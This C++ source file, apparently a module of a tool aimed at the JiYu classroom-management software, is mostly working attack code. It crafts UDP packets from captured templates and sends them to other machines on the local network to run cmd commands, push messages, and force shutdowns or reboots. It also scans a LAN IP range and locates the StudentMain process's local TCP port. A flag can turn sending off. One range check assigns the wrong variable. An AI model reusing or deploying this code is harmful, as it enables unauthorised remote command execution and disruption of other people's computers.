#include "stdafx.h"
#include "JyUdpAttack.h"
#include "NetUtils.h"
#include "Logger.h"
#include "App.h"
#include "AppPublic.h"
#include "TrainerWorker.h"
#include "StringHlp.h"
#include <ws2tcpip.h>

JyUdpAttack* JyUdpAttack::currentJyUdpAttack = nullptr;
extern LoggerInternal* currentLogger;
extern JTApp* currentApp;

JyUdpAttack::JyUdpAttack()
{
    currentJyUdpAttack = this;
}
JyUdpAttack::~JyUdpAttack()
{
    currentJyUdpAttack = nullptr;
}

struct ScanIPSubTask {
    std::list<std::wstring> address;
    JyUdpAttack* inst;
};
struct SendTask {
    std::wstring cmdString;
    std::wstring ip;
    JyUdpAttack* inst;
    DWORD port;
    BYTE data[SEND_BUFFER_SIZE];
};

// 把 UTF-16LE 文本写入指令包的指定偏移：先清空整个文本区，再按缓冲区剩余空间截断写入，终止符随清空得到保证。
// 原实现按文本原长直接覆盖模板，有两个问题：
//   1) 模板在文本区之后留有抓包时的残留字节（cmd 模板偏移 105 起是 "cmd.exe"），短文本之后没有终止符，
//      接收端会把残留一并读出；
//   2) 文本超出缓冲区剩余空间时 memcpy_s 触发无效参数。
static void PutPacketText(BYTE* packet, size_t offset, const std::wstring& text) {
    const size_t room = SEND_BUFFER_SIZE - offset;
    const size_t maxChars = room / sizeof(wchar_t) - 1;
    const size_t cnt = text.length() < maxChars ? text.length() : maxChars;
    memset(packet + offset, 0, room);
    memcpy_s(packet + offset, room, text.data(), cnt * sizeof(wchar_t));
}

void JyUdpAttack::ScanNetworkIP(HWND hWnd, std::wstring &start, std::wstring &end, std::wstring& host, std::wstring& current)
{
    saningIPsAddrStart = start;
    saningIPsAddrEnd = end;
	saningIPsReceivehWnd = hWnd;
    saningIPsAddrPrev = host;
    saningIPsAddrCurrent = current;
    if (isSaningIPs) {
        currentLogger->LogWarn(L"Current scan is in progress, please wait");
        return;
    }
	CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)ScanNetworkIPThread, this, NULL, NULL);
}
void JyUdpAttack::CheckStudentMainTCPPort(HWND hWnd)
{
    checkStudentMainTCPPortReceivehhWnd = hWnd;
    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)CheckStudentMainTCPPortThread, this, NULL, NULL);
}
void JyUdpAttack::SendCommand(std::wstring& ip, DWORD port, std::wstring& cmd)
{
    SendTask* task = new SendTask();
    task->cmdString = FormatString(L"[%s:%d] CMD => %s", ip.c_str(), port, cmd.c_str());
    task->ip = ip;
    task->port = port;
    task->inst = this;
    if (!enableRemoteCmd) {
        // 界面可见反馈：否则点击按钮后没有任何提示，无法区分“已禁用”与“故障”
        OutputDebugString(L"UDP SendCommand 已被禁用（enableRemoteCmd=false）\n");
        TaskFeedbackMessage(task, new std::wstring(L"未发送：UDP 远程指令已被禁用（enableRemoteCmd=false）"));
        delete task;
        return;
    }
    memcpy_s(task->data, SEND_BUFFER_SIZE, basePack[BASE_PACK_CMD], PACK_BUFFER_SIZE);
    PutPacketText(task->data, 100, cmd);

    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)SendThread, task, NULL, NULL);
}
void JyUdpAttack::SendText(std::wstring& ip, DWORD port, std::wstring& cmd)
{
    SendTask* task = new SendTask();
    task->cmdString = FormatString(L"[%s:%d] MSG => %s", ip.c_str(), port, cmd.c_str());
    task->ip = ip;
    task->port = port;
    task->inst = this;
    if (!enableRemoteCmd) {
        OutputDebugString(L"UDP SendText 已被禁用（enableRemoteCmd=false）\n");
        TaskFeedbackMessage(task, new std::wstring(L"未发送：UDP 远程指令已被禁用（enableRemoteCmd=false）"));
        delete task;
        return;
    }
    memcpy_s(task->data, SEND_BUFFER_SIZE, basePack[BASE_PACK_MSG], PACK_BUFFER_SIZE);
    PutPacketText(task->data, 56, cmd);

    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)SendThread, task, NULL, NULL);
}
void JyUdpAttack::SendShutdown(std::wstring& ip, DWORD port)
{
    SendTask* task = new SendTask();
    task->cmdString = FormatString(L"[%s:%d] => shutdown", ip.c_str(), port);
    task->ip = ip;
    task->port = port;
    task->inst = this;
    if (!enableRemoteCmd) {
        OutputDebugString(L"UDP SendShutdown 已被禁用（enableRemoteCmd=false）\n");
        TaskFeedbackMessage(task, new std::wstring(L"未发送：UDP 远程指令已被禁用（enableRemoteCmd=false）"));
        delete task;
        return;
    }
    memcpy_s(task->data, SEND_BUFFER_SIZE, basePack[BASE_PACK_SHUTDOWN], PACK_BUFFER_SIZE);

    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)SendThread, task, NULL, NULL);
}
void JyUdpAttack::SendReboot(std::wstring& ip, DWORD port)
{
    SendTask* task = new SendTask();
    task->cmdString = FormatString(L"[%s:%d] => reboot", ip.c_str(), port);
    task->ip = ip;
    task->port = port;
    task->inst = this;
    if (!enableRemoteCmd) {
        OutputDebugString(L"UDP SendReboot 已被禁用（enableRemoteCmd=false）\n");
        TaskFeedbackMessage(task, new std::wstring(L"未发送：UDP 远程指令已被禁用（enableRemoteCmd=false）"));
        delete task;
        return;
    }
    memcpy_s(task->data, SEND_BUFFER_SIZE, basePack[BASE_PACK_REBOOT], PACK_BUFFER_SIZE);

    CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)SendThread, task, NULL, NULL);
}

void JyUdpAttack::TaskFeedbackMessage(struct SendTask* task, std::wstring* msg) {
    *msg = task->cmdString + L" == " + *msg;
    // 所有权约定：指针经 WPARAM 移交给 AttackWindow::onWndProc，由它 delete。
    // 若结果窗口已销毁，SendMessage 不会投递这条消息，继续移交就会泄漏，因此就地释放并转到调试输出。
    HWND hWnd = task->inst->sendResultReceivehWnd;
    if (hWnd && IsWindow(hWnd)) {
        SendMessage(hWnd, WM_MY_SEND_ADD_RESULT, (WPARAM)msg, NULL);
        return;
    }
    OutputDebugString(msg->c_str());
    delete msg;
}
DWORD __stdcall JyUdpAttack::SendThread(void* data) {
    auto task = (SendTask*)data;

    TaskFeedbackMessage(task, new std::wstring(L"开始发送"));

    int sockfd;
    struct sockaddr_in dest_addr;
 
    struct in_addr s = {};
    // 解析失败时不得继续：原实现未检查返回值，会把数据包发往未初始化的地址
    if (InetPton(AF_INET, task->ip.c_str(), &s) != 1) {
        TaskFeedbackMessage(task, FormatStringPtr(L"目标 IP 地址无效：%s", task->ip.c_str()));
        delete task;
        return 1;
    }

    dest_addr.sin_addr.s_addr = s.s_addr;
    dest_addr.sin_family = AF_INET;
    dest_addr.sin_port = htons((u_short)task->port);

    //发UDP包
    sockfd = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sockfd != INVALID_SOCKET) {

        int optval = 1;
        setsockopt(sockfd, SOL_SOCKET, SO_REUSEADDR, (const char*)&optval, sizeof(int));

        int sendBytes;
        // Winsock 的错误码取自 WSAGetLastError，errno 在 Windows 上不会被套接字函数设置
        if ((sendBytes = sendto(sockfd,
            (const char*)task->data, sizeof(task->data), 0,
            (sockaddr*)&dest_addr, sizeof(sockaddr))) == -1)
            TaskFeedbackMessage(task, FormatStringPtr(L"send失败: %d", WSAGetLastError()));
        else 
            TaskFeedbackMessage(task, FormatStringPtr(L"发送成功。%d 字节", sendBytes));
           
        closesocket(sockfd);
    }
    else 
        TaskFeedbackMessage(task, FormatStringPtr(L"socket失败: %d", WSAGetLastError()));

    delete task;
    return 0;
}
DWORD __stdcall JyUdpAttack::CheckStudentMainTCPPortThread(void* data) {
    auto _this = (JyUdpAttack*)data;

    TrainerWorker* worker = currentApp->GetTrainerWorker();
    DWORD studentMainPid = worker->GetStudentMainPid();

    currentLogger->Log(L"[CheckStudentMainTCPPortThread] StudentMainPid is : %d", studentMainPid);

    if (studentMainPid <= 4) {
        currentLogger->LogError2(L"[CheckStudentMainTCPPortThread] Not found student main pid!");
        SendMessage(_this->checkStudentMainTCPPortReceivehhWnd, WM_MY_GET_SM_TICP_PORT_FINISH, (WPARAM)NOT_FOUND_JY_PORT, NULL);
        return -1;
    }

    DWORD dwSize = sizeof(MIB_TCPTABLE_OWNER_PID);
    PMIB_TCPTABLE_OWNER_PID netProcess = (PMIB_TCPTABLE_OWNER_PID)malloc(sizeof(MIB_TCPTABLE_OWNER_PID));
    memset(netProcess, 0, dwSize);
    if (GetExtendedTcpTable(netProcess, &dwSize, TRUE, AF_INET, TCP_TABLE_OWNER_PID_ALL, 0) == ERROR_INSUFFICIENT_BUFFER)
    {
        free(netProcess);

        netProcess = (PMIB_TCPTABLE_OWNER_PID)malloc(dwSize);
        memset(netProcess, 0, dwSize);

        if (GetExtendedTcpTable(netProcess, &dwSize, TRUE, AF_INET, TCP_TABLE_OWNER_PID_ALL, 0) != NO_ERROR)
        {
            if (netProcess)
            {
                free(netProcess);
                netProcess = NULL;
            }
            currentLogger->LogError2(L"[CheckStudentMainTCPPortThread] GetExtendedTcpTable failed : %d", GetLastError());
            SendMessage(_this->checkStudentMainTCPPortReceivehhWnd, WM_MY_GET_SM_TICP_PORT_FINISH, (WPARAM)FAILED_FOUND_JY_PORT, NULL);
            return 0;
        }
    }

    if (netProcess)
    {
        ULONG addr = 0;
        struct in_addr s;
        InetPton(AF_INET, L"127.0.0.1", &s);

        for (UINT i = 0; i < netProcess->dwNumEntries; i++)
        {
            MIB_TCPROW_OWNER_PID* current = &netProcess->table[i];
            if (current->dwState == MIB_TCP_STATE_LISTEN) {
                //查找TCP连接，本地地址是127.0.0.1
                if (current->dwOwningPid == studentMainPid && current->dwLocalAddr == s.s_addr)
                {
                    SendMessage(_this->checkStudentMainTCPPortReceivehhWnd, WM_MY_GET_SM_TICP_PORT_FINISH, (WPARAM)ntohs((u_short)current->dwLocalPort), NULL);
                    //break;
                }
            }
        }
        currentLogger->Log(L"[CheckStudentMainTCPPortThread] Search finish, count: %d", netProcess->dwNumEntries);
    }
    else {
        currentLogger->LogError2(L"GetExtendedTcpTable failed : %d", GetLastError());
    }
    return 0;
}
DWORD __stdcall JyUdpAttack::ScanNetworkIPThread(JyUdpAttack* inst)
{
	inst->isSaningIPs = true;

    int lastDotIndex = inst->saningIPsAddrStart.find_last_of(L'.');
    std::wstring startIndex = inst->saningIPsAddrStart.substr(lastDotIndex + 1);
    lastDotIndex = inst->saningIPsAddrEnd.find_last_of(L'.');
    std::wstring endIndex = inst->saningIPsAddrEnd.substr(lastDotIndex + 1);

    int startIndexNumber = _wtoi(startIndex.c_str());
    int endIndexNumber = _wtoi(endIndex.c_str());

    if (startIndexNumber < 0) startIndexNumber = 0;
    if (endIndexNumber > 255) startIndexNumber = 255;

    InetPton(AF_INET, inst->saningIPsAddrCurrent.c_str(), &inst->saningIPsAddrLocal);

    std::vector<std::wstring> addressList;

    for (int i = startIndexNumber; i <= endIndexNumber; i++) {
        wchar_t buf[32];
        swprintf_s(buf, L"%s.%d", inst->saningIPsAddrPrev.c_str(), i);
        addressList.push_back(std::wstring(buf));
    }

    WSADATA sock;

    if (WSAStartup(MAKEWORD(2, 2), &sock) == 0)
    {
        int current = 0;
        int count = addressList.size() / 10; if (count < 1) count = 1;
        inst->saningIPsWorkingThread = count;
        for (auto i = 0; i < count; i++) {
            ScanIPSubTask* currentTask = new ScanIPSubTask();
            for(int j = 0; j < 10 && current < (int)addressList.size(); j++, current++)  
                currentTask->address.push_back(addressList[current]);
            currentTask->inst = inst;

            CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)ScanNetworkIPSubTaskThread, currentTask, NULL, NULL);
        }

        while (inst->saningIPsWorkingThread > 0)
            Sleep(200);

        WSACleanup();
    }

	inst->isSaningIPs = false;
	SendMessage(inst->saningIPsReceivehWnd, WM_MY_SCAN_IP_FINISH, NULL, NULL);

    return 0;
}
DWORD __stdcall JyUdpAttack::ScanNetworkIPSubTaskThread(void* data) {
    auto currentTask = (ScanIPSubTask*)data;
    for (std::wstring ip : currentTask->address)
    {
        wchar_t nameDest[100] = { 0 };
        unsigned char mac[6] = { 0 };
        std::wstring hostName;

        if (NetUtils::GetMacByIP(ip.c_str(), currentTask->inst->saningIPsAddrLocal.s_addr, mac))
        {
            swprintf_s(nameDest, L" %.2X-%.2X-%.2X-%.2X-%.2X-%.2X\n",
                (UINT)(mac[0]), (UINT)mac[1], (UINT)mac[2], (UINT)mac[3], (UINT)mac[4], (UINT)mac[5]);

            JyNetworkIP* data = new JyNetworkIP();
            data->hostName = nameDest;
            data->ipAddress = ip.c_str();
            SendMessage(currentTask->inst->saningIPsReceivehWnd, WM_MY_SCAN_IP_ADD, (WPARAM)data, NULL);
        }
    }

    currentTask->inst->saningIPsLock.Lock();
    currentTask->inst->saningIPsWorkingThread--;
    currentTask->inst->saningIPsLock.UnLock();

    delete currentTask;
    return 0;
}


